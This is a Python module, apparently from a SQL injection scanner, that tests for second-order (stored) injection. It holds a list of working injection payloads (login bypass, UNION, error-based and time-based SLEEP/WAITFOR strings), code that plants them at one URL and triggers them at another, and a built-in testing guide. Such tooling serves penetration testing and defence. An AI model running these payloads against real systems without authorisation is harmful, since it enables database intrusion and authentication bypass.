"""Second-order SQL injection technique."""

from typing import Dict, List, Optional, Tuple, Callable
from dataclasses import dataclass
from .base import BaseTechnique, TechniqueResult
from ..core.injector import InjectionPoint


@dataclass
class SecondOrderConfig:
    """Configuration for second-order injection testing."""
    inject_url: str          # URL where payload is injected
    inject_method: str       # HTTP method for injection
    inject_data: str         # POST data for injection (if applicable)
    trigger_url: str         # URL where payload is triggered
    trigger_method: str      # HTTP method for trigger
    trigger_data: str        # POST data for trigger (if applicable)


class SecondOrder(BaseTechnique):
    """Second-order (stored) SQL injection detection."""

    name = "Second-order"
    risk_level = 2

    # Payloads that might be stored and executed later
    STORAGE_PAYLOADS = [
        # Basic injection attempts
        "' OR '1'='1",
        "' OR '1'='1'-- -",
        "' OR 1=1-- -",
        '" OR "1"="1',
        "admin'-- -",
        "admin'/*",

        # Time-based for blind confirmation
        "'; SELECT SLEEP(5)-- -",
        "'; WAITFOR DELAY '0:0:5'-- -",
        "'; SELECT pg_sleep(5)-- -",

        # Error-based
        "' AND 1=CONVERT(int,@@version)-- -",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))-- -",

        # UNION-based (for later extraction)
        "' UNION SELECT NULL,NULL,NULL-- -",

        # Username/password bypass
        "admin'--",
        "' OR 'x'='x",
        "' OR 1=1#",
        "') OR ('1'='1",
    ]

    # Common second-order scenarios
    COMMON_SCENARIOS = [
        {
            'name': 'User Registration -> Profile View',
            'inject_point': 'username',
            'description': 'Payload in username executed when profile is viewed',
        },
        {
            'name': 'Password Reset -> Email',
            'inject_point': 'email',
            'description': 'Payload in email executed in password reset flow',
        },
        {
            'name': 'Search Save -> Search History',
            'inject_point': 'search_query',
            'description': 'Saved search query executed when history is viewed',
        },
        {
            'name': 'Comment/Post -> View Thread',
            'inject_point': 'content',
            'description': 'Payload in comment executed when thread is loaded',
        },
        {
            'name': 'File Upload -> Download/Process',
            'inject_point': 'filename',
            'description': 'Payload in filename executed during file operations',
        },
    ]

    def __init__(self, *args, config: SecondOrderConfig = None, **kwargs):
        super().__init__(*args, **kwargs)
        self.config = config
        self.stored_payloads: List[str] = []

    def set_config(self, config: SecondOrderConfig):
        """Set second-order injection configuration."""
        self.config = config

    def get_payloads(self):
        """Generate second-order payloads."""
        for payload in self.STORAGE_PAYLOADS:
            yield payload

    def test(self, point: InjectionPoint) -> Optional[TechniqueResult]:
        """
        Test for second-order injection.

        This requires a two-step process:
        1. Inject payload at storage point
        2. Trigger payload at execution point

        Without explicit config, this method provides guidance.
        """
        if not self.config:
            return TechniqueResult(
                vulnerable=False,
                payload="",
                confidence=0.0,
                dbms=None,
                details={
                    'message': 'Second-order testing requires configuration',
                    'help': self.get_testing_guide(),
                }
            )

        return self._test_with_config(point)

    def _test_with_config(self, point: InjectionPoint) -> Optional[TechniqueResult]:
        """Test second-order injection with configuration."""
        for payload in self.STORAGE_PAYLOADS:
            # Step 1: Store the payload
            stored = self._store_payload(payload)
            if not stored:
                continue

            # Step 2: Trigger the payload
            triggered, details = self._trigger_payload()

            if triggered:
                return TechniqueResult(
                    vulnerable=True,
                    payload=payload,
                    confidence=0.7,  # Lower confidence for second-order
                    dbms=details.get('dbms'),
                    details={
                        'inject_url': self.config.inject_url,
                        'trigger_url': self.config.trigger_url,
                        **details
                    }
                )

        return None

    def _store_payload(self, payload: str) -> bool:
        """Store payload at injection point."""
        if not self.config:
            return False

        # Build request with payload
        data = self.config.inject_data
        if data and '{payload}' in data:
            data = data.replace('{payload}', payload)

        resp, _ = self.requester.request(
            method=self.config.inject_method,
            url=self.config.inject_url,
            data=data
        )

        if resp and resp.status_code in [200, 201, 302]:
            self.stored_payloads.append(payload)
            return True

        return False

    def _trigger_payload(self) -> Tuple[bool, Dict]:
        """Trigger stored payload and check for execution."""
        if not self.config:
            return False, {}

        resp, response_time = self.requester.request(
            method=self.config.trigger_method,
            url=self.config.trigger_url,
            data=self.config.trigger_data
        )

        if resp is None:
            return False, {}

        details = {}

        # Check for SQL errors (indicates execution)
        has_error, dbms = self.response_analyzer.detect_sql_error(resp.text)
        if has_error:
            details['dbms'] = dbms
            details['detection_method'] = 'error'
            return True, details

        # Check for time delay (time-based payloads)
        if response_time > 4.5:  # Assuming 5 second sleep payloads
            details['detection_method'] = 'time'
            details['response_time'] = response_time
            return True, details

        # Check for response differences
        if self.baseline_response:
            if self.response_analyzer.is_different(resp):
                details['detection_method'] = 'response_diff'
                return True, details

        return False, {}

    def test_manual(self, inject_func: Callable[[str], bool],
                    trigger_func: Callable[[], Tuple[bool, Dict]]) -> Optional[TechniqueResult]:
        """
        Test second-order injection with custom inject/trigger functions.

        Args:
            inject_func: Function that takes payload and returns success
            trigger_func: Function that returns (vulnerable, details)
        """
        for payload in self.STORAGE_PAYLOADS:
            if inject_func(payload):
                is_vuln, details = trigger_func()
                if is_vuln:
                    return TechniqueResult(
                        vulnerable=True,
                        payload=payload,
                        confidence=0.7,
                        dbms=details.get('dbms'),
                        details=details
                    )

        return None

    @staticmethod
    def get_testing_guide() -> str:
        """Return guide for second-order injection testing."""
        return """
Second-Order SQL Injection Testing Guide
=========================================

Second-order injection occurs when user input is stored and later
used in a SQL query without proper sanitization.

Testing Steps:
1. Identify storage points (registration, profile update, comments, etc.)
2. Identify trigger points (profile view, search, admin panels, etc.)
3. Inject payloads at storage points
4. Trigger stored payloads at execution points
5. Monitor for SQL errors, time delays, or behavior changes

Common Scenarios:
- Username stored during registration, used in profile queries
- Email stored during signup, used in password reset
- Search terms saved, used in search history
- Comments/posts stored, used in thread display

Configuration Example:
    config = SecondOrderConfig(
        inject_url='http://target.com/register',
        inject_method='POST',
        inject_data='username={payload}&password=test&email=test@test.com',
        trigger_url='http://target.com/profile',
        trigger_method='GET',
        trigger_data=None
    )

Tips:
- Test both error-based and time-based payloads
- Monitor application logs if accessible
- Use unique markers in payloads to identify trigger
- Test with different user roles/permissions
"""
